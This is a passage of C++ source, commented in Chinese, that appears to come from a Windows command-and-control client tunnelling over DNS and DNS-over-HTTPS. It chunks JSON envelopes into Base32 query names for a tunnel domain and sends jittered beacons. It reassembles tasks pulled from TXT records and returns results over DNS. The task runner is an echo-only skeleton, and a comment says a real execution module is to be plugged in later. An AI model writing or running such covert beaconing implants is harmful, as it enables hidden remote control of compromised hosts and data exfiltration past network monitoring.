                    why = std::string("TLS certificate chain/hostname check failed: ") + buf;
                    ok = false;
                }
                CertFreeCertificateChain(chain);
            }
            CertFreeCertificateChainEngine(engine);
        }
    }
    CertFreeCertificateContext(cert);
    return ok;
}

struct QueryOutcome {
    bool ok = false;         // 本次查询完成（含“无任务”空应答）
    bool no_task = false;    // 空 TXT / 无记录 / NXDOMAIN，等价 HTTP 204
    bool nxdomain = false;
    bool retryable = false;
    int rc = 0;
    std::string code;
    std::string why;
    std::vector<std::string> txt_records;
    std::string a_bytes;
    uint32_t ttl = 0;
    bool has_ttl = false;
    long long duration_ms = 0;
};

struct Transport {
    const Config* cfg = nullptr;
    bool doh = false;
    HINTERNET hSession = nullptr;
    TlsMaterial tls;
    DohUrl doh_url;
};

std::string winhttp_err_text(DWORD e) {
    switch (e) {
        case ERROR_WINHTTP_TIMEOUT: return "12002 ERROR_WINHTTP_TIMEOUT";
        case ERROR_WINHTTP_NAME_NOT_RESOLVED: return "12007 ERROR_WINHTTP_NAME_NOT_RESOLVED";
        case ERROR_WINHTTP_INVALID_OPTION: return "12009 ERROR_WINHTTP_INVALID_OPTION";
        case ERROR_WINHTTP_LOGIN_FAILURE: return "12015 ERROR_WINHTTP_LOGIN_FAILURE";
        case ERROR_WINHTTP_OPERATION_CANCELLED: return "12017 ERROR_WINHTTP_OPERATION_CANCELLED";
        case ERROR_WINHTTP_CANNOT_CONNECT: return "12029 ERROR_WINHTTP_CANNOT_CONNECT";
        case ERROR_WINHTTP_CONNECTION_ERROR: return "12030 ERROR_WINHTTP_CONNECTION_ERROR";
        case ERROR_WINHTTP_INVALID_SERVER_RESPONSE: return "12152 ERROR_WINHTTP_INVALID_SERVER_RESPONSE";
        case ERROR_WINHTTP_SECURE_FAILURE: return "12175 ERROR_WINHTTP_SECURE_FAILURE";
        default: return "winhttp/win32 error " + std::to_string(e);
    }
}

// WinHTTP 错误分类：12002 超时；12007/12029/12030 及未知错误按网络错误重试；
// 12015（代理/登录认证）→ E_PERM；12175（TLS 失败）→ E_VERIFY，均不可重试。
void classify_winhttp_error(DWORD e, QueryOutcome& r) {
    const std::string txt = winhttp_err_text(e);
    if (e == ERROR_WINHTTP_TIMEOUT) {
        r.rc = 2;
        r.code = "E_TIMEOUT";
        r.why = txt;
        r.retryable = true;
    } else if (e == ERROR_WINHTTP_LOGIN_FAILURE) {
        r.rc = 4;
        r.code = "E_PERM";
        r.why = txt;
        r.retryable = false;
    } else if (e == ERROR_WINHTTP_SECURE_FAILURE) {
        r.rc = 3;
        r.code = "E_VERIFY";
        r.why = txt;
        r.retryable = false;
    } else {
        r.rc = 2;
        r.code = "E_NET";
        r.why = txt;
        r.retryable = true;
    }
}

// DoH 查询（RFC 8484）：POST 时请求体为未编码的 DNS wire-format 消息；GET 时 ?dns=<base64url 无填充>。
// 请求头 Accept/Content-Type 为 application/dns-message；DNS ID 用 0（RFC 8484 §4.1 的 SHOULD）。
QueryOutcome doh_query(Transport& t, const std::string& qname, uint16_t qtype) {
    QueryOutcome r;
    const auto t0 = now_steady();
    std::string wire;
    std::string why;
    if (!build_dns_query(qname, qtype, 0, wire, why)) {
        r.rc = 3;
        r.code = "E_FRAME";
        r.why = why;
        return r;
    }
    if (wire.size() > kMaxDnsWireBytes) {
        r.rc = 3;
        r.code = "E_FRAME";
        r.why = "DNS query wire message exceeds 65535 bytes";
        return r;
    }
    const bool use_post = (t.cfg->doh_method == "post");
    std::wstring object_w;
    if (use_post) {
        object_w = utf8_to_wide(t.doh_url.path_query);
    } else {
        object_w = utf8_to_wide(build_doh_get_object(t.doh_url.path_query, wire));
    }
    HINTERNET hConnect = WinHttpConnect(t.hSession, utf8_to_wide(t.doh_url.host).c_str(), t.doh_url.port, 0);
    if (!hConnect) {
        classify_winhttp_error(GetLastError(), r);
        r.duration_ms = steady_ms_since(t0);
        return r;
    }
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, use_post ? L"POST" : L"GET", object_w.c_str(), nullptr,
                                            WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES,
                                            WINHTTP_FLAG_SECURE | WINHTTP_FLAG_REFRESH);
    if (!hRequest) {
        classify_winhttp_error(GetLastError(), r);
        WinHttpCloseHandle(hConnect);
        r.duration_ms = steady_ms_since(t0);
        return r;
    }
    // 只让 WinHTTP 忽略“未知 CA”，主机名、有效期等仍由栈检查；随后 verify_server_cert 用
    // <TLS_CA> 与 <TLS_PIN_SHA256> 做自己的校验，校验失败绝不继续读取响应体。
    DWORD sec_flags = SECURITY_FLAG_IGNORE_UNKNOWN_CA;
    WinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS, &sec_flags, sizeof(sec_flags));
    std::wstring headers = L"Accept: application/dns-message\r\n";
    if (use_post) headers += L"Content-Type: application/dns-message\r\n";
    BOOL sent = FALSE;
    if (use_post) {
        // WinHttpSendRequest 的 lpOptional 缓冲在 ReceiveResponse 完成前必须保持有效（此处 wire 在作用域内）
        sent = WinHttpSendRequest(hRequest, headers.c_str(), static_cast<DWORD>(-1), &wire[0],
                                  static_cast<DWORD>(wire.size()), static_cast<DWORD>(wire.size()), 0);
    } else {
        sent = WinHttpSendRequest(hRequest, headers.c_str(), static_cast<DWORD>(-1), WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
    }
    if (!sent) {
        classify_winhttp_error(GetLastError(), r);
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        r.duration_ms = steady_ms_since(t0);
        return r;
    }
    if (!WinHttpReceiveResponse(hRequest, nullptr)) {
        classify_winhttp_error(GetLastError(), r);
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        r.duration_ms = steady_ms_since(t0);
        return r;
    }
    // TLS 校验：必须在处理任何响应内容之前完成；失败按 E_VERIFY（退出码 3）且不重试。
    if (!verify_server_cert(hRequest, t.tls, why)) {
        r.rc = 3;
        r.code = "E_VERIFY";
        r.why = why;
        r.retryable = false;
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        r.duration_ms = steady_ms_since(t0);
        return r;
    }
    DWORD status = 0;
    DWORD status_len = sizeof(status);
    if (!WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER, WINHTTP_HEADER_NAME_BY_INDEX,
                             &status, &status_len, WINHTTP_NO_HEADER_INDEX)) {
        classify_winhttp_error(GetLastError(), r);
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        r.duration_ms = steady_ms_since(t0);
        return r;
    }
    if (status != 200) {
        // RFC 8484 §4.2.1：非 2xx 不包含 DNS 应答，按 HTTP 语义分类；429/5xx 可重试。
        if (status == 401) {
            r.rc = 4;
            r.code = "E_AUTH";
            r.retryable = false;
        } else if (status == 403) {
            r.rc = 4;
            r.code = "E_PERM";
            r.retryable = false;
        } else if (status == 404) {
            r.rc = 1;
            r.code = "E_NOT_FOUND";
            r.retryable = false;
        } else if (status == 429) {
            r.rc = 2;
            r.code = "E_RATE_LIMIT";
            r.retryable = true;
        } else if (status >= 500) {
            r.rc = 2;
            r.code = "E_INTERNAL";
            r.retryable = true;
        } else if (status == 406 || status == 415) {
            r.rc = 3;
            r.code = "E_TYPE";
            r.retryable = false;
        } else {
            r.rc = 2;
            r.code = "E_NET";
            r.retryable = false;
        }
        r.why = "DoH HTTP status " + std::to_string(status);
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        r.duration_ms = steady_ms_since(t0);
        return r;
    }
    // Content-Type 必须是 application/dns-message（允许其后带 ;参数）。
    {
        wchar_t ct_buf[256];
        DWORD ct_len = sizeof(ct_buf);
        std::string ct;
        if (WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_CONTENT_TYPE, WINHTTP_HEADER_NAME_BY_INDEX, ct_buf, &ct_len,
                                WINHTTP_NO_HEADER_INDEX)) {
            ct = lower_ascii(wide_to_utf8(std::wstring(ct_buf, ct_len / sizeof(wchar_t))));
            const size_t semi = ct.find(';');
            if (semi != std::string::npos) ct = ct.substr(0, semi);
            ct = trim_ascii(ct);
        }
        if (ct != "application/dns-message") {
            r.rc = 3;
            r.code = "E_TYPE";
            r.why = "DoH response Content-Type is '" + (ct.empty() ? std::string("<missing>") : ct) +
                    "', expected application/dns-message";
            r.retryable = false;
            WinHttpCloseHandle(hRequest);
            WinHttpCloseHandle(hConnect);
            r.duration_ms = steady_ms_since(t0);
            return r;
        }
    }
    // 读取响应体：WinHttpReadData 同步模式下返回 TRUE 且读出 0 字节表示结束；上限 65535 字节。
    std::string body;
    bool read_ok = true;
    for (;;) {
        char buf[8192];
        DWORD got = 0;
        if (!WinHttpReadData(hRequest, buf, sizeof(buf), &got)) {
            classify_winhttp_error(GetLastError(), r);
            read_ok = false;
            break;
        }
        if (got == 0) break;
        body.append(buf, got);
        if (body.size() > kMaxDnsWireBytes) {
            r.rc = 3;
            r.code = "E_FRAME";
            r.why = "DoH response body exceeds 65535 bytes";
            r.retryable = false;
            read_ok = false;
            break;
        }
    }
    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    r.duration_ms = steady_ms_since(t0);
    if (!read_ok) return r;

    DnsMsgInfo info;
    if (!parse_dns_response(body, 0, info, why)) {
        r.rc = 3;
        r.code = "E_FRAME";
        r.why = why;
        r.retryable = false;
        return r;
    }
    r.ttl = info.min_ttl;
    r.has_ttl = info.has_ttl;
    if (info.tc) {
        // DoH 本身走 HTTP 流，正常不应出现 TC；若出现则视为异常响应并重试，避免把截断内容当完整分片。
        r.rc = 3;
        r.code = "E_FRAME";
        r.why = "DoH response has TC bit set";
        r.retryable = true;
        return r;
    }
    if (info.rcode == 0) {
        r.ok = true;
        r.txt_records = info.txt_records;
        r.a_bytes = info.a_bytes;
        if (r.txt_records.empty() && r.a_bytes.empty()) r.no_task = true;
    } else if (info.rcode == 3) {  // NXDOMAIN：按 D04 视为本轮无任务
        r.ok = true;
        r.no_task = true;
        r.nxdomain = true;
    } else if (info.rcode == 2) {  // SERVFAIL：不得当作无任务
        r.rc = 2;
        r.code = "E_INTERNAL";
        r.why = "DNS RCODE=SERVFAIL";
        r.retryable = true;
    } else if (info.rcode == 5) {  // REFUSED：映射 E_AUTH/E_PERM 语义
        r.rc = 4;
        r.code = "E_AUTH";
        r.why = "DNS RCODE=REFUSED";
        r.retryable = false;
    } else if (info.rcode == 4) {
        r.rc = 3;
        r.code = "E_TYPE";
        r.why = "DNS RCODE=NOTIMP";
        r.retryable = false;
    } else {
        r.rc = 3;
        r.code = "E_FRAME";
        r.why = "DNS RCODE=" + std::to_string(info.rcode);
        r.retryable = false;
    }
    return r;
}

// 传统 DNS 查询：DnsQuery_A 的 pExtra 按 Microsoft Learn 必须为 NULL，解析器取自系统网络配置；
// DNS_QUERY_BYPASS_CACHE 绕过本机解析器缓存、DNS_QUERY_NO_HOSTS_FILE 不查 hosts、
// DNS_QUERY_TREAT_AS_FQDN 禁止追加搜索后缀。TC 截断时由系统解析器按 DNS_QUERY_STANDARD 语义改用 TCP 重试。
QueryOutcome classic_query(Transport& t, const std::string& qname, uint16_t qtype) {
    (void)t;
    QueryOutcome r;
    const auto t0 = now_steady();
    PDNS_RECORDA records = nullptr;
    const DWORD options = DNS_QUERY_BYPASS_CACHE | DNS_QUERY_NO_HOSTS_FILE | DNS_QUERY_TREAT_AS_FQDN;
    const DNS_STATUS st = DnsQuery_A(qname.c_str(), qtype, options, nullptr, &records, nullptr);
    r.duration_ms = steady_ms_since(t0);
    if (st == 0) {
        r.ok = true;
        for (const DNS_RECORDA* rec = records; rec; rec = rec->pNext) {
            if (rec->wType == DNS_TYPE_TEXT) {
                std::string joined;
                const DWORD n = rec->Data.TXT.dwStringCount;
                for (DWORD i = 0; i < n; ++i) {
                    const char* s = rec->Data.TXT.pStringArray[i];
                    if (!s) continue;
                    // Windows 把每个 <character-string> 存成 NUL 结尾的 ANSI 串；按 RFC 1035 上限 255 截断读取。
                    size_t sl = 0;
                    while (sl < 255 && s[sl] != '\0') ++sl;
                    joined.append(s, sl);
                }
                if (!joined.empty()) r.txt_records.push_back(joined);
                if (!r.has_ttl || rec->dwTtl < r.ttl) {
                    r.ttl = rec->dwTtl;
                    r.has_ttl = true;
                }
            } else if (rec->wType == DNS_TYPE_A) {
                // DNS_A_DATA.IpAddress 在内存中按网络序保存 4 字节（127.0.0.1 -> 7F 00 00 01）
                const unsigned char* p = reinterpret_cast<const unsigned char*>(&rec->Data.A.IpAddress);
                r.a_bytes.append(reinterpret_cast<const char*>(p), 4);
                if (!r.has_ttl || rec->dwTtl < r.ttl) {
                    r.ttl = rec->dwTtl;
                    r.has_ttl = true;
                }
            }
        }
        if (r.txt_records.empty() && r.a_bytes.empty()) r.no_task = true;
        if (records) DnsRecordListFree(records, DnsFreeRecordList);
        return r;
    }
    if (records) DnsRecordListFree(records, DnsFreeRecordList);
    if (st == DNS_ERROR_RCODE_NAME_ERROR) {
        r.ok = true;
        r.no_task = true;
        r.nxdomain = true;
        return r;
    }
    if (st == DNS_INFO_NO_RECORDS) {
        r.ok = true;
        r.no_task = true;
        return r;
    }
    if (st == DNS_ERROR_RCODE_SERVER_FAILURE) {
        r.rc = 2;
        r.code = "E_INTERNAL";
        r.why = "DNS RCODE=SERVFAIL";
        r.retryable = true;
    } else if (st == DNS_ERROR_TRY_AGAIN_LATER || st == ERROR_TIMEOUT || st == DNS_ERROR_RCODE_SERVER_FAILURE) {
        r.rc = 2;
        r.code = "E_TIMEOUT";
        r.why = "DNS transient failure: " + std::to_string(st);
        r.retryable = true;
    } else if (st == DNS_ERROR_RCODE_REFUSED) {
        r.rc = 4;
        r.code = "E_AUTH";
        r.why = "DNS RCODE=REFUSED";
        r.retryable = false;
    } else if (st == DNS_ERROR_RCODE_NOT_IMPLEMENTED) {
        r.rc = 3;
        r.code = "E_TYPE";
        r.why = "DNS RCODE=NOTIMP";
        r.retryable = false;
    } else if (st == DNS_ERROR_RCODE_FORMAT_ERROR) {
        r.rc = 3;
        r.code = "E_FRAME";
        r.why = "DNS RCODE=FORMERR";
        r.retryable = false;
    } else if (st == DNS_ERROR_RCODE_NAME_ERROR) {
        r.ok = true;
        r.no_task = true;
        r.nxdomain = true;
    } else {
        r.rc = 2;
        r.code = "E_NET";
        r.why = "DnsQuery_A failed: " + std::to_string(st);
        r.retryable = true;
    }
    return r;
}

// 可被 Ctrl+C 打断的毫秒等待：每 100 ms 检查一次停止标志。
void abortable_sleep_ms(long long ms) {
    const long long end = steady_now_ms() + ms;
    while (!g_stop) {
        const long long left = end - steady_now_ms();
        if (left <= 0) break;
        Sleep(static_cast<DWORD>(std::min<long long>(left, 100)));
    }
}

// 单块查询 + 超时/可重试错误重传：最多 kMaxQueryAttempts 次，退避 500/1000 ms。
QueryOutcome query_with_retry(Transport& t, const std::string& qname, uint16_t qtype, const std::string& sid,
                              const std::string& tid) {
    QueryOutcome out;
    for (int attempt = 1; attempt <= kMaxQueryAttempts; ++attempt) {
        out = t.doh ? doh_query(t, qname, qtype) : classic_query(t, qname, qtype);
        if (out.ok || !out.retryable || attempt == kMaxQueryAttempts) break;
        log_event("WARN", "dns.retry", out.rc, "DNS query failed, retransmitting (attempt " + std::to_string(attempt) + "/" +
                  std::to_string(kMaxQueryAttempts) + ")", out.code + ": " + out.why, sid, tid);
        abortable_sleep_ms(static_cast<long long>(kRetryBackoffBaseMs) * (1LL << (attempt - 1)));
        if (g_stop) break;
    }
    return out;
}

struct SendResult {
    bool ok = false;
    int rc = 0;
    std::string code;
    std::string why;
    std::vector<std::string> downlinks;  // 各块应答里的 TXT 记录原文（待按信封解析）
    std::string a_bytes;                 // 各块应答里的 A 记录 4 字节块拼接
    size_t chunks = 0;
    size_t envelope_bytes = 0;
};

// 把一条信封 JSON 按 <CHUNK_SIZE> 切块并逐块查询；每个 QNAME 携带 seq-total / idx-count / Base32 数据。
// 同一信封的所有块共享 seq=0、total=1（本卡出站 beacon/result/error 均为单分片）。
SendResult send_envelope(Transport& t, const Config& cfg, const std::string& env_json, int env_seq, int env_total,
                         const std::string& sid, const std::string& tid, const char* tag) {
    SendResult sr;
    sr.envelope_bytes = env_json.size();
    if (env_json.size() > cfg.max_frame) {
        sr.rc = 3;
        sr.code = "E_FRAME";
        sr.why = "outbound envelope exceeds MAX_FRAME";
        return sr;
    }
    const std::vector<std::string> chunks = chunk_bytes(env_json, cfg.chunk_size);
    sr.chunks = chunks.size();
    if (chunks.size() > kMaxChunksPerEnvelope) {
        sr.rc = 3;
        sr.code = "E_FRAME";
        sr.why = "outbound envelope needs more than 1024 DNS chunks";
        return sr;
    }
    for (size_t idx = 0; idx < chunks.size(); ++idx) {
        std::string qname;
        std::string why;
        if (!build_qname(cfg.tunnel_domain, env_seq, env_total, static_cast<int>(idx), static_cast<int>(chunks.size()),
                         chunks[idx], qname, why)) {
            sr.rc = 3;
            sr.code = "E_FRAME";
            sr.why = why;
            return sr;
        }
        QueryOutcome q = query_with_retry(t, qname, DNS_TYPE_TEXT, sid, tid);
        if (!q.ok) {
            sr.rc = q.rc;
            sr.code = q.code;
            sr.why = q.why;
            return sr;
        }
        log_event("DEBUG", "dns.query", 0,
                  std::string(tag) + " chunk " + std::to_string(idx + 1) + "/" + std::to_string(chunks.size()) +
                      " qname=" + qname + " ttl=" + (q.has_ttl ? std::to_string(q.ttl) : std::string("-")),
                  "", sid, tid, static_cast<long long>(qname.size()), q.duration_ms);
        if (q.has_ttl && q.ttl > 5) {
            // D04 §10.1：动态应答 TTL 建议 0 或 ≤5 秒；TTL 偏大时递归解析器可能缓存旧分片。
            log_event("WARN", "dns.ttl", 0, "answer TTL > 5s, resolver cache may return a stale fragment", "", sid, tid);
        }
        for (const std::string& rec : q.txt_records) sr.downlinks.push_back(rec);
        sr.a_bytes += q.a_bytes;
    }
    sr.ok = true;
    return sr;
}

// ---------------------------------------------------------------------------
// 十一、下行信封处理、任务骨架与主循环
// ---------------------------------------------------------------------------
struct DownlinkContext {
    Reassembler reasm;
    std::deque<CompleteMessage> ready;
    std::map<std::string, std::string> result_cache;  // tid -> 已发送的 result 信封（幂等重发，最多 256 条）
    bool rate_limited = false;
};

// 处理一条 TXT 应答：解码 → 解析信封 → 校验 sid → 交给重组器；重组完成后进入 ready 队列。
void accept_txt_record(const std::string& raw, const Config& cfg, DownlinkContext& ctx, const std::string& sid_base) {
    std::string env_text;
    std::string why;
    if (raw.empty()) {
        log_event("DEBUG", "poll.empty", 0, "empty TXT answer: no task this round", "", sid_base, "");
        return;
    }
    if (!decode_txt_envelope_text(raw, env_text, why)) {
        log_event("WARN", "txt.invalid", 3, "TXT answer is not a valid envelope", "E_VERIFY: " + why, sid_base, "");
        return;
    }
    if (env_text.size() > cfg.max_frame) {
        log_event("WARN", "envelope.invalid", 3, "TXT envelope exceeds MAX_FRAME", "E_FRAME", sid_base, "");
        return;
    }
    Envelope env;
    ErrInfo ei;
    if (!parse_envelope(env_text, cfg.max_frame, env, ei)) {
        log_event("WARN", "envelope.invalid", ei.rc, "downlink envelope rejected", ei.code + ": " + ei.why, sid_base, "");
        return;
    }
    if (env.sid != cfg.session_id) {
        log_event("WARN", "envelope.foreign_sid", 4, "envelope sid does not match this session", "E_AUTH", sid_base,
                  env.tid);
        return;
    }
    CompleteMessage done;
    std::string note;
    const Reassembler::Status st = ctx.reasm.feed(env, ei, &done, note);
    if (st == Reassembler::kError) {
        log_event("WARN", "reasm.error", ei.rc, "fragment rejected, buffer dropped", ei.code + ": " + ei.why, sid_base,
                  env.tid);
        return;
    }
    if (!note.empty()) {
        log_event("DEBUG", "reasm.dup", 0, note + " (seq=" + std::to_string(env.seq) + ")", "", sid_base, env.tid);
    }
    if (st == Reassembler::kComplete) {
        ctx.ready.push_back(std::move(done));
    }
}

void arrive_downlinks(const std::vector<std::string>& texts, const Config& cfg, DownlinkContext& ctx,
                      const std::string& sid, const std::string& tid) {
    for (const std::string& t : texts) accept_txt_record(t, cfg, ctx, sid);
    std::vector<std::pair<std::string, std::string>> dropped;
    const int n = ctx.reasm.sweep(steady_now_ms(), dropped);
    for (const auto& d : dropped) {
        log_event("WARN", "reasm.timeout", 2, "reassembly buffer timed out after 120s, dropped", "E_TIMEOUT", d.first, d.second);
    }
    (void)n;
    (void)tid;
}

// 校验任务 data 对象（D04 §4.2 / D03 §7.2）：command 非空 1–128 字符；args 字符串数组 ≤32 项、每项 ≤512 字节；
// timeout_s 可选 1–3600。任何一项不合法按 E_ARG 处理。
bool validate_task_data(const Json& d, std::string& command, std::vector<std::string>& args, std::string& why) {
    if (d.type != Json::OBJ) {
        why = "task data is not an object";
        return false;
    }
    const Json* jc = d.find("command");
    if (!jc || jc->type != Json::STR || jc->s.empty() || jc->s.size() > 128) {
        why = "command missing or not 1-128 chars";
        return false;
    }
    command = jc->s;
    args.clear();
    const Json* ja = d.find("args");
    if (ja) {
        if (ja->type != Json::ARR || ja->arr.size() > 32) {
            why = "args must be a string array with at most 32 items";
            return false;
        }
        for (const Json& a : ja->arr) {
            if (a.type != Json::STR || a.s.size() > 512) {
                why = "args item must be a string of at most 512 bytes";
                return false;
            }
            args.push_back(a.s);
        }
    }
    const Json* jt = d.find("timeout_s");
    if (jt) {
        if (jt->type != Json::NUM || !jt->is_int || jt->i < 1 || jt->i > 3600) {
            why = "timeout_s must be an integer in 1..3600";
            return false;
        }
    }
    return true;
}

std::string join_args(const std::vector<std::string>& args) {
    std::string out;
    for (size_t i = 0; i < args.size(); ++i) {
        if (i) out.push_back(' ');
        out += args[i];
    }
    return out;
}

// 任务骨架：只实现 echo（把 args 用单个空格拼接后作为 result 的 utf8 data，rc=0/E_OK）；
// 其他命令不执行任何进程，返回 rc=1/E_ARG。真实执行模块由 R-C2X-130 接入，替换本函数即可。
std::string process_task_skeleton(const Config& cfg, const CompleteMessage& m, std::string& command_out, int& task_rc) {
    Json d;
    std::string jerr;
    std::string command;
    std::vector<std::string> args;
    task_rc = 1;
    if (!parse_json_object_strict(m.payload, d, jerr)) {
        return make_error_json(cfg.session_id, m.tid, 1, "E_ARG", "task data is not a JSON object", unix_now_ms());
    }
    std::string why;
    if (!validate_task_data(d, command, args, why)) {
        return make_error_json(cfg.session_id, m.tid, 1, "E_ARG", "invalid task: " + why, unix_now_ms());
    }
    command_out = command;
    if (command == "echo") {
        task_rc = 0;
        return make_result_json(cfg.session_id, m.tid, 0, "E_OK", join_args(args), unix_now_ms());
    }
    return make_result_json(cfg.session_id, m.tid, 1, "E_ARG", "unsupported command in skeleton: " + command, unix_now_ms());
}

// 处理 ack 信封的 data：收齐时 data.received=true 与 task_state；未收齐时 data.received_chunks。
void handle_ack_payload(const CompleteMessage& m, const Config& cfg) {
    Json d;
    std::string jerr;
    if (!parse_json_object_strict(m.payload, d, jerr)) {
        log_event("WARN", "ack.invalid", 3, "ack data is not a JSON object", "E_JSON: " + jerr, m.sid, m.tid);
        return;
    }
    const Json* jr = d.find("received");
    if (jr && jr->type == Json::BOOL && jr->b) {
        const Json* js = d.find("task_state");
        const std::string state = (js && js->type == Json::STR) ? js->s : std::string("unknown");
        log_event("INFO", "result.ok", 0, "result acknowledged: task_state=" + state, "", m.sid, m.tid);
        return;
    }
    const Json* jc = d.find("received_chunks");
    if (jc && jc->type == Json::NUM && jc->is_int) {
        const Json* jt = d.find("total");
        const std::string total = (jt && jt->type == Json::NUM && jt->is_int) ? std::to_string(jt->i) : std::string("?");
        log_event("INFO", "result.partial", 0, "ack received_chunks=" + std::to_string(jc->i) + " total=" + total, "",
                  m.sid, m.tid);
        return;
    }
    log_event("WARN", "ack.invalid", 0, "ack data has neither received=true nor received_chunks", "", m.sid, m.tid);
    (void)cfg;
}

// 处理 error 信封：E_AUTH/E_PERM 返回退出码 4；E_RATE_LIMIT 置退避标志；其余按级别记录。
int handle_error_envelope(const CompleteMessage& m, DownlinkContext& ctx) {
    const int rc = short_code_rc(m.err);
    log_event(rc >= 3 ? "ERROR" : "WARN", "server.error", rc, "server returned error envelope", m.err, m.sid, m.tid,
              static_cast<long long>(m.payload.size()));
    if (m.err == "E_AUTH" || m.err == "E_PERM") return 4;
    if (m.err == "E_RATE_LIMIT") ctx.rate_limited = true;
    return 0;
}

// 处理 ready 队列中的完整消息：task → 骨架执行并回传 result；ack → 记录；error → 分类处理。
// 回传 result 后得到的 TXT 应答（ack/error）继续进入同一循环处理；最多 4 层防止异常服务端造成无限递归。
int drain_ready(Transport& t, const Config& cfg, DownlinkContext& ctx, int depth) {
    while (!ctx.ready.empty()) {
        if (depth > 4) {
            log_event("WARN", "downlink.depth", 3, "downlink processing depth exceeded, dropping remaining messages",
                      "E_FRAME", cfg.session_id, "");
            ctx.ready.clear();
            return 0;
        }
        CompleteMessage m = std::move(ctx.ready.front());
        ctx.ready.pop_front();
        if (m.type == "task") {
            auto cached = ctx.result_cache.find(m.tid);
            std::string outbound;
            if (cached != ctx.result_cache.end()) {
                // D04 幂等：已完成任务再次收到时不重复执行，重发原 result。
                log_event("INFO", "task.duplicate", 0, "task already completed, resending cached result", "", cfg.session_id, m.tid);
                outbound = cached->second;
            } else {
                std::string command;
                int task_rc = 1;
                outbound = process_task_skeleton(cfg, m, command, task_rc);
                if (outbound.rfind("{\"v\":1,\"type\":\"error\"", 0) == 0) {
                    log_event("WARN", "task.invalid", 1, "task rejected: " + command, "E_ARG", cfg.session_id, m.tid);
                } else {
                    log_event("INFO", "task.handled", task_rc, "task handled by echo skeleton: command=" + command, "",
                              cfg.session_id, m.tid, static_cast<long long>(outbound.size()));
                }
                if (ctx.result_cache.size() >= 256) ctx.result_cache.erase(ctx.result_cache.begin());
                ctx.result_cache[m.tid] = outbound;
            }
            const char* kind = (outbound.find("\"type\":\"error\"") != std::string::npos) ? "error" : "result";
            SendResult sr = send_envelope(t, cfg, outbound, 0, 1, cfg.session_id, m.tid, kind);
            if (!sr.ok) {
                log_event("ERROR", "result.fail", sr.rc, std::string(kind) + " send failed", sr.code + ": " + sr.why,
                          cfg.session_id, m.tid);
                return sr.rc;
            }
            log_event("INFO", std::string(kind) + ".sent", 0,
                      std::string(kind) + " sent over DNS: chunks=" + std::to_string(sr.chunks),
                      "", cfg.session_id, m.tid, static_cast<long long>(sr.envelope_bytes));
            arrive_downlinks(sr.downlinks, cfg, ctx, cfg.session_id, m.tid);
            abortable_sleep_ms(20);  // 轻微间隔，避免同一轮内结果与下一轮轮询挤在一起
            const int erc = drain_ready(t, cfg, ctx, depth + 1);
            if (erc != 0) return erc;
        } else if (m.type == "ack") {
            handle_ack_payload(m, cfg);
        } else if (m.type == "error") {
            const int erc = handle_error_envelope(m, ctx);
            if (erc != 0) return erc;
        } else {
            log_event("DEBUG", "envelope.unexpected", 0, "unexpected downlink type ignored: " + m.type, "", cfg.session_id, m.tid);
        }
    }
    return 0;
}

// 计算本轮轮询间隔：interval ×（1 ± jitter/100），在 [interval*(100-jitter)/100, interval*(100+jitter)/100] 内均匀取整。
long long compute_sleep_ms(const Config& cfg) {
    const long long base = static_cast<long long>(cfg.beacon_interval) * 1000LL;
    if (cfg.jitter == 0) return base;
    const long long span = 2LL * cfg.jitter + 1;
    const long long delta = static_cast<long long>(random_u32() % static_cast<unsigned int>(span)) - cfg.jitter;
    return base + base * delta / 100;
}

int run_loop(const Config& cfg, Transport& tr) {
    const std::string sid = cfg.session_id;
    DownlinkContext ctx;
    int rounds = 0;
    int last_rc = 0;
    while (!g_stop && (cfg.max_beacons == 0 || rounds < cfg.max_beacons)) {
        ++rounds;
        const long long ts = unix_now_ms();
        const std::string beacon = make_beacon_json(sid, ts);
        SendResult sr = send_envelope(tr, cfg, beacon, 0, 1, sid, "", "beacon");
        if (!sr.ok) {
            log_event("ERROR", "beacon.fail", sr.rc, "beacon send failed", sr.code + ": " + sr.why, sid, "");
            return sr.rc == 0 ? 2 : sr.rc;
        }
        log_event("INFO", "beacon.sent", 0,
                  "beacon sent: mode=" + cfg.mode + " chunks=" + std::to_string(sr.chunks) +
                      " envelope_bytes=" + std::to_string(sr.envelope_bytes),
                  "", sid, "", static_cast<long long>(beacon.size()));
        if (!sr.a_bytes.empty()) {
            // D04 §10.1：A 记录只用于短确认；把 4 字节小块按大端拼成 32 位确认值记录，不当作任务载荷。
            const unsigned long ack_val = sr.a_bytes.size() >= 4 ? read_u32(sr.a_bytes, 0) : 0;
            log_event("DEBUG", "dns.a_ack", 0,
                      "short A-record ack bytes=" + std::to_string(sr.a_bytes.size()) + " first_u32=" + std::to_string(ack_val),
                      "", sid, "", static_cast<long long>(sr.a_bytes.size()));
        }
        arrive_downlinks(sr.downlinks, cfg, ctx, sid, "");
        const int drc = drain_ready(tr, cfg, ctx, 0);
        if (drc != 0) return drc;
        last_rc = 0;
        if (g_stop || (cfg.max_beacons > 0 && rounds >= cfg.max_beacons)) break;
        long long sleep_ms = compute_sleep_ms(cfg);
        if (ctx.rate_limited) {
            // 收到 E_RATE_LIMIT 时本轮额外等待一个基础间隔，避免继续冲击服务端限流。
            sleep_ms += static_cast<long long>(cfg.beacon_interval) * 1000LL;
            log_event("WARN", "poll.rate_limited", 2, "rate limited by server; backing off", "E_RATE_LIMIT", sid, "");
            ctx.rate_limited = false;
        }
        log_event("DEBUG", "beacon.sleep", 0, "sleep until next beacon", "", sid, "", -1, sleep_ms);
        abortable_sleep_ms(sleep_ms);
    }
    log_event("INFO", "dns.stop", 0, "client stopped", "", sid, "");
    return last_rc;
}

// ---------------------------------------------------------------------------
// 十二、离线自检（--selftest）：不联网，覆盖编码、标签、分片、重组、超时、DoH 查询构造
// ---------------------------------------------------------------------------
int run_selftest() {
    int checks = 0;
    int failed = 0;
    auto check = [&](bool cond, const char* name) {
